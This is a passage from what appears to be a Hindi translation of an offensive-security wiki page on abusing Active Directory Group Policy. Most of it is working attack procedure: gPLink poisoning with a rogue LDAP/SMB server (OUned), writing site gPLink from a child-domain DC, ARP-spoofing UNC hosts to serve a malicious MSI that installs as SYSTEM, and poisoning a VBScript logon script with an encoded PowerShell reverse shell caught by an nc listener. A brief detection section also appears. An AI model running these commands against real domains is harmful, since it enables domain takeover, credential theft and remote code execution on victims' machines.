**उपयोगकर्ता GPO का विशेष मामला:** MS16-072 के बाद भी, Windows **उसी TCP कनेक्शन** में दो SMB2 सत्र बनाता है: उपयोगकर्ता सत्र `GPT.INI` पढ़ता है, फिर कंप्यूटर-खाता सत्र `ScheduledTasks.xml` जैसे प्रभावी कॉन्फ़िगरेशन पढ़ता है। इसलिए दुष्ट सर्वर को प्रमाणीकरण स्थिति, सत्र कुंजियों और हस्ताक्षर कुंजियों का अनुक्रमण केवल सॉकेट से नहीं, बल्कि SMB2 `SessionId` के आधार पर करना चाहिए। GPOddity/OUned में एम्बेड किया गया Scapy फ़ॉर्क इसे `SMBStreamSocketMultiplexing` और मल्टीप्लेक्सिंग-सक्षम `SMBServer` के ज़रिए लागू करता है; अन्यथा, एकल-सत्र वाले Impacket/Scapy सर्वर गलत हस्ताक्षर स्थिति का पुनः उपयोग करते हैं और उपयोगकर्ता नीतियों पर विफल हो जाते हैं।<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>OUned से `gPLink` में ज़हर भरना

किसी OU, Site अथवा Domain पर `WriteGPLink`, `GenericWrite` या समकक्ष नियंत्रण होने पर, हमलावर ऐसा लिंक जोड़ सकता है जिसका GPC DN हमलावर-नियंत्रित LDAP होस्ट से उपलब्ध कराया जाता है। यह तकनीक मूल रूप से Petros Koutroumpis ने प्रस्तुत की थी; [OUned](https://github.com/synacktiv/OUned) LDAP में लिखने और दुर्भावनापूर्ण GPC/GPT शृंखला को स्वचालित करता है।<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

पीड़ित पहले दुष्ट LDAP सेवा से प्रमाणित होता है और एक GPC प्राप्त करता है जिसका `gPCFileSysPath` दुष्ट SMB सेवा की ओर इंगित करता है; फिर वह SMB से प्रमाणित होता है और प्रदान किया गया GPT लागू करता है। इसलिए OUned को LDAP SPN वाले खाते, SMB के लिए HOST SPN वाले मशीन खाते (एक ही मशीन खाता दोनों आवश्यकताएँ पूरी कर सकता है), और ऐसे DNS रिज़ॉल्यूशन या रिवर्स फ़ॉरवर्डिंग की आवश्यकता होती है जो पोर्ट 389 और 445 को ऑपरेटर होस्ट तक भेजे।<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

OUned का एम्बेडेड Scapy LDAP सर्वर वास्तविक नियंत्रित सेवा कुंजी से Kerberos/SPNEGO को सत्यापित करता है और JSON से मनमाना GPC डेटा प्रदान करता है। खाली JSON कुंजी rootDSE का मॉडल है, `base64:` प्रीफ़िक्स बाइनरी मानों को दर्शाते हैं, और सर्वर add/delete/modify/search के साथ-साथ `BASE`, `LEVEL` और `SUBTREE` खोजों का समर्थन करता है; यह बिना सुरक्षा, केवल अखंडता या गोपनीयता पर बातचीत कर सकता है। इससे यह सेवा तब फिर से इस्तेमाल की जा सकती है जब कोई अन्य Windows घटक हमलावर-नियंत्रित LDAP संदर्भ का अनुसरण करता है, लेकिन प्रमाणित LDAP पर ज़ोर देता है।<sup>[[15]](#references)</sup>

यह न मानें कि किसी खाते का पासवर्ड डमी डोमेन में सिंक्रनाइज़ करने से हर Kerberos कुंजी फिर से बन जाएगी: RC4 पासवर्ड से प्राप्त होता है, जबकि AES string-to-key में प्रिंसिपल के होस्टनाम/डोमेन से प्राप्त salt भी इस्तेमाल होता है। `KerberosSSP` को वास्तविक खाता AES कुंजी देने से, मशीन खाते के स्वयं-लिखने योग्य `msDS-SupportedEncryptionTypes` में ऐसा बदलाव करके RC4 लागू करने की ज़रूरत नहीं पड़ती जो पहचान में आ सकता है।<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>डिटेक्शन संकेत

`gPCFileSysPath` या `gPLink` में बदलावों का GPO संस्करण में हुए बदलावों और नए Immediate/Scheduled Task XML से मिलान करें। अनपेक्षित नामकरण संदर्भों के लिंक, स्वीकृत DC/SYSVOL समूह से बाहर के UNC होस्ट, मशीन-खाता नामों को दूसरी ओर भेजने वाले DNS रिकॉर्ड, असामान्य मशीन खातों के LDAP/CIFS सेवा टिकटों, और RC4 सक्षम करने वाले `msDS-SupportedEncryptionTypes` बदलावों की जाँच करें।<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>चाइल्ड DC से क्रॉस-डोमेन साइट GPO लिंक करना

AD साइट ऑब्जेक्ट फ़ॉरेस्ट-व्यापी Configuration naming context में रहते हैं, किसी डोमेन OU में नहीं। यदि आपके पास **राइटेबल चाइल्ड-डोमेन DC पर SYSTEM** का नियंत्रण है, तो आप उस DC की स्थानीय Configuration प्रतिकृति के माध्यम से किसी साइट का `gPLink` लिख सकते हैं। इसके बाद चाइल्ड डोमेन में होस्ट किया गया GPO, उस साइट में मौजूद अन्य डोमेन के कंप्यूटरों तक पहुँच सकता है, जिनमें रूट-डोमेन DC भी शामिल है। यह ट्रस्ट के पार SID इंजेक्ट करने पर निर्भर नहीं करता। यह साइट पर प्रत्यायोजित `WriteGPLink` ACE होने से अलग है: केवल चाइल्ड-डोमेन एडमिन टोकन आवश्यक सुरक्षा संदर्भ नहीं है।<sup>[[19]](#references)[[20]](#references)</sup>

`Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site` से लक्ष्य DC की साइट पहचानें।<sup>[[23]](#references)</sup> चाइल्ड-डोमेन GPO तैयार करें, जिसमें **कंप्यूटर-साइड** कार्रवाई हो, जैसे [ऊपर](#abuse-gpo---new-gpoimmediatetask) बताई गई Immediate Task। GroupPolicyBackdoor कंप्यूटर-नाम फ़िल्टर के साथ कोई टास्क इंजेक्ट कर सकता है, जिससे साइट में केवल चुने हुए होस्ट ही इसे चलाएँ।<sup>[[20]](#references)[[22]](#references)</sup> पुष्टि करें कि लक्ष्य कंप्यूटर के पास चाइल्ड-डोमेन GPO पर **Read** और **Apply Group Policy** अनुमतियाँ हैं और वह LDAP तथा SMB के माध्यम से इसके GPC/GPT तक पहुँच सकता है।<sup>[[20]](#references)[[24]](#references)</sup>

SYSTEM के रूप में चल रहे शेल से **चाइल्ड DC पर**, `-Server` के साथ `New-GPLink` को उसी DC की ओर निर्देशित करें। इस ओवरराइड के बिना, cmdlet किसी दूसरे DC से संपर्क कर सकता है, जहाँ चाइल्ड DC की स्थानीय SYSTEM SID के पास साइट पर लिखने का कोई अधिकार नहीं होता। `-Domain` निर्दिष्ट करें, ताकि cmdlet चाइल्ड डोमेन में GPO का पता लगा सके।<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Configuration-पार्टिशन प्रतिकृति और नीति रीफ़्रेश होने तक प्रतीक्षा करें, फिर केवल `gPLink` मान नहीं, बल्कि **लक्ष्य DC पर परिणामी नीति** सत्यापित करें। यह मार्ग विफल हो जाता है यदि लक्ष्य चाइल्ड-डोमेन GPO तक पहुँच नहीं सकता या उसे फ़िल्टर कर दिया जाता है। ट्रस्ट-बाउंड्री के संदर्भ के लिए, [फ़ॉरेस्ट प्रिविलेज एस्केलेशन](../#exploit-writeable-configuration-nc) देखें।<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + UNC पथ हाइजैकिंग (ARP स्पूफ़िंग)

किसी OU/डोमेन पर `WriteGPLink` होने से आप लक्ष्य कंटेनर की `gPLink` विशेषता में बदलाव करके, GPO को स्वयं संपादित किए बिना **मौजूदा GPO को लागू करने के लिए बाध्य** कर सकते हैं। यह तब दिलचस्प हो जाता है जब लिंक किया गया GPO पहले से ही **UNC पथों** (`\\HOST\share\...`) के ज़रिए दूरस्थ सामग्री का संदर्भ देता है, क्योंकि प्रमाणित उपयोगकर्ता **SYSVOL** पढ़ सकते हैं और ऑफ़लाइन पुनः उपयोग योग्य नीतियाँ खोज सकते हैं।<sup>[[11]](#references)</sup>

उच्च-स्तरीय कार्यप्रवाह:

1. OU पर `WriteGPLink` रखने वाले प्रिंसिपल की पहचान करने और उस OU के भीतर कंप्यूटरों/उपयोगकर्ताओं की सूची बनाने के लिए BloodHound का उपयोग करें।
2. `SYSVOL` की केवल-पठन प्रति बनाएँ और UNC पथों का संदर्भ देने वाले **Software Installation**, **ड्राइव मैपिंग** (`Drives.xml`) तथा **लॉगऑन/स्टार्टअप स्क्रिप्ट** खोजने के लिए GPO का विश्लेषण करें।
3. DFS/डोमेन-नेमस्पेस पथों के बजाय **सीधे होस्टनाम** की ओर संकेत करने वाली नीतियों को प्राथमिकता दें (उदाहरण के लिए `\\DC02\share\pkg.msi`), क्योंकि L2 स्पूफ़िंग से होस्टनाम-आधारित पथों को दूसरी ओर भेजना आसान होता है।
4. लक्ष्य OU के `gPLink` में चुना हुआ GPO GUID जोड़ें, ताकि पीड़ित उस पहले से मौजूद नीति को प्रोसेस करे।
5. उसी ब्रॉडकास्ट डोमेन पर UNC होस्ट को ARP स्पूफ़ करें और उसका IP स्थानीय रूप से बाइंड करें (`ip addr add <target_ip>/32 dev <iface>`), ताकि पीड़ित का SMB ट्रैफ़िक आपके होस्ट तक पहुँचे।
6. हमलावर SMB सर्वर (उदाहरण के लिए `smbserver.py`) से अपेक्षित पथ/फ़ाइलनाम उपलब्ध कराएँ और सामान्य नीति प्रोसेसिंग की प्रतीक्षा करें।

`SYSVOL` संग्रह और GPO सहसंबंध का उदाहरण:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

मौजूदा GPO को लक्ष्य OU से लिंक करें:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Software Installation UNC हाइजैक -> SYSTEM

यदि लिंक किया गया GPO किसी UNC पथ से MSI परिनियोजित करता है, तो क्लाइंट उसे **कंप्यूटर स्टार्टअप** के दौरान प्राप्त करेगा और **`NT AUTHORITY\SYSTEM`** के रूप में इंस्टॉल करेगा। संदर्भित होस्ट का स्पूफिंग करके और **उसी शेयर/पथ/नाम** के अंतर्गत दुर्भावनापूर्ण MSI उपलब्ध कराकर, आप `WriteGPLink` को **SYSVOL में बदलाव किए बिना** SYSTEM कोड निष्पादन में बदल सकते हैं।

महत्वपूर्ण सीमाएँ:

- **समय महत्वपूर्ण है**: नया लिंक नीति रिफ़्रेश के समय दिखाई देता है (आमतौर पर ~90 मिनट), लेकिन **सॉफ़्टवेयर इंस्टॉलेशन** आम तौर पर **रीबूट** पर ट्रिगर होता है।
- Windows Installer आम तौर पर पैकेज को **`ProductCode`** के ज़रिए ट्रैक करता है। यदि उत्पाद पहले से इंस्टॉल है, तो परिनियोजन छोड़ा जा सकता है।
- इंस्टॉलर द्वारा अस्वीकृत होने से बचने के लिए, दुष्ट MSI में बदलाव करके उसका **`ProductCode`** और **`PackageCode`** उस वैध पैकेज से मेल कराएँ जिसकी GPO अपेक्षा करता है।
- पुरानी `.aas` विज्ञापन फ़ाइलें `SYSVOL` में रह सकती हैं, इसलिए इस पर भरोसा करने से पहले पुष्टि करें कि परिनियोजन अब भी सक्रिय दिखाई देता है।

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>ड्राइव-मैप UNC हाइजैक -> NTLM कैप्चर / WebDAV रिले

`Drives.xml` में GPP ड्राइव मैपिंग के कारण उपयोगकर्ता लॉगऑन या फिर से कनेक्ट होने के दौरान कॉन्फ़िगर किए गए UNC पथ पर प्रमाणीकरण करते हैं। यदि आप संदर्भित होस्ट का स्पूफिंग करते हैं, तो **NetNTLMv2** कैप्चर कर सकते हैं। यदि SMB को जानबूझकर विफल किया जाए, तो Windows **WebDAV** के ज़रिए फिर कोशिश कर सकता है और **HTTP पर NTLM** भेज सकता है, जिसे **LDAP(S)**, **AD CS** या **SMB** पर रिले करना कहीं अधिक लचीला होता है।

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>लॉगऑन/स्टार्टअप स्क्रिप्ट UNC हाइजैक

यही तरीका `SYSVOL` में मिली UNC-होस्टेड स्क्रिप्ट पर भी लागू होता है:

- **लॉगऑन स्क्रिप्ट** आम तौर पर **उपयोगकर्ता** के संदर्भ में निष्पादित होती हैं।
- **स्टार्टअप स्क्रिप्ट** आम तौर पर **कंप्यूटर / SYSTEM** के संदर्भ में निष्पादित होती हैं।

यदि स्क्रिप्ट पथ किसी ऐसे होस्टनाम की ओर इंगित करता है जिसका स्पूफिंग किया जा सकता है, तो UNC होस्ट को रीडायरेक्ट करें और अपेक्षित स्थान से प्रतिस्थापन स्क्रिप्ट सामग्री उपलब्ध कराएँ।

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>SYSVOL/NETLOGON लॉगऑन स्क्रिप्ट पॉइज़निंग

`\\<dc>\SYSVOL\<domain>\scripts\` या `\\<dc>\NETLOGON\` के अंतर्गत लिखने योग्य पथ, GPO के ज़रिए उपयोगकर्ता लॉगऑन के समय निष्पादित होने वाली लॉगऑन स्क्रिप्ट में छेड़छाड़ की अनुमति देते हैं। इससे लॉगऑन करने वाले उपयोगकर्ताओं के सुरक्षा संदर्भ में कोड निष्पादन संभव होता है।

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>लॉगऑन स्क्रिप्ट ढूँढें
- कॉन्फ़िगर की गई लॉगऑन स्क्रिप्ट के लिए उपयोगकर्ता एट्रिब्यूट की जाँच करें:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- शॉर्टकट या स्क्रिप्ट के संदर्भ खोजने के लिए डोमेन शेयरों को क्रॉल करें:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- SYSVOL/NETLOGON में मौजूद लक्ष्यों का पता लगाने के लिए `.lnk` फ़ाइलों को पार्स करें (यह एक उपयोगी DFIR तरकीब है और सीधे GPO तक पहुँच न रखने वाले हमलावरों के लिए भी काम की है):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- यदि मौजूद हो, तो BloodHound उपयोगकर्ता ऑब्जेक्ट का लॉगऑन-स्क्रिप्ट एट्रिब्यूट `scriptPath` दिखाता है। GPO में कॉन्फ़िगर की गई लॉगऑन स्क्रिप्ट एक अलग नीति संदर्भ है, इसलिए लागू GPO का भी निरीक्षण करें।

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>लिखने की पहुँच की पुष्टि करें (शेयर सूची पर भरोसा न करें)
स्वचालित टूलिंग SYSVOL/NETLOGON को केवल-पठन के रूप में दिखा सकती है, भले ही उस सटीक स्क्रिप्ट की NTFS ACL अलग हो। उस फ़ाइल और उसकी पैरेंट डायरेक्टरी का केवल-पठन निरीक्षण करके शुरुआत करें; मेल खाने वाले Allow ACE अभी भी संभावित विकल्प हैं, क्योंकि प्रभावी SMB और NTFS पहुँच, Deny ACE और मौजूदा टोकन—सभी मायने रखते हैं:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

अधिकृत लेखन परीक्षण लक्ष्य-विशिष्ट और पूर्ववत किया जा सकने वाला होना चाहिए, और मूल स्क्रिप्ट का बैकअप लेकर उसे बहाल करना चाहिए। केवल पहुँच जाँचने के लिए किसी काम कर रही लॉगऑन स्क्रिप्ट को अधिलेखित न करें; सफल लेखन अगले उपयोगकर्ता के लॉगऑन पर चल सकता है।

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>RCE के लिए VBScript लॉगऑन स्क्रिप्ट को दूषित करें
रिवर्स शेल लॉन्च करने वाला PowerShell कमांड जोड़ें (revshells.com से जनरेट करें) और व्यावसायिक कार्यक्षमता बाधित होने से बचाने के लिए मूल लॉजिक बनाए रखें:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

अपने होस्ट पर सुनें और अगले इंटरैक्टिव लॉगऑन की प्रतीक्षा करें:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- निष्पादन लॉगऑन करने वाले उपयोगकर्ता के टोकन के अंतर्गत होता है (SYSTEM के नहीं)। दायरा उस GPO लिंक (OU, साइट, डोमेन) का है जो उस स्क्रिप्ट को लागू करता है।
- उपयोग के बाद मूल सामग्री/टाइमस्टैम्प बहाल करके सफ़ाई करें।


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Active Directory ACL/ACE का दुरुपयोग](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [विशेषाधिकार प्राप्त खाते और टोकन विशेषाधिकार](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – ACL अटैक पाथ अपडेट](https://wald0.com/?p=112)
- [4] [ActiveDirectoryRights एनम - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Active Directory में ACL के साथ विशेषाधिकार बढ़ाना](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Active Directory विशेषाधिकारों और विशेषाधिकार प्राप्त खातों की स्कैनिंग](https://adsecurity.org/?p=3658)
- [7] [ActiveDirectoryAccessRule कंस्ट्रक्टर - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Linux से AD एट्रिब्यूट/UAC संचालन](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (समूह सदस्यता)](https://www.samba.org/)
- [10] [HTB Puppy: AD ACL का दुरुपयोग, KeePassXC Argon2 क्रैकिंग और DC एडमिन तक पहुँचने के लिए DPAPI डिक्रिप्शन](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: कोड निष्पादन और NTLM रिले के लिए GPO UNC पाथ का अपहरण](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: NTLM रिले के ज़रिए Active Directory GPO का शोषण, और भी बहुत कुछ](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU में हँसी-मज़ाक? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: Active Directory में छिपी Organizational Units के ACL अटैक वेक्टर का शोषण](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [नेटवर्क पर वैध Active Directory सेवाओं का अनुकरण: GPO शोषण का मामला](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: हरक्यूलिस — OU मूवमेंट और इनहेरिटेड ACL का दुरुपयोग](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [डोमेन के बीच सुरक्षा सीमा के रूप में SID फ़िल्टर? (भाग 4) - साइट पर GPO हमला](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [साइट अनसीन: Active Directory साइटों की गणना और उन पर हमला](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Windows में Group Policy का दायरा - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
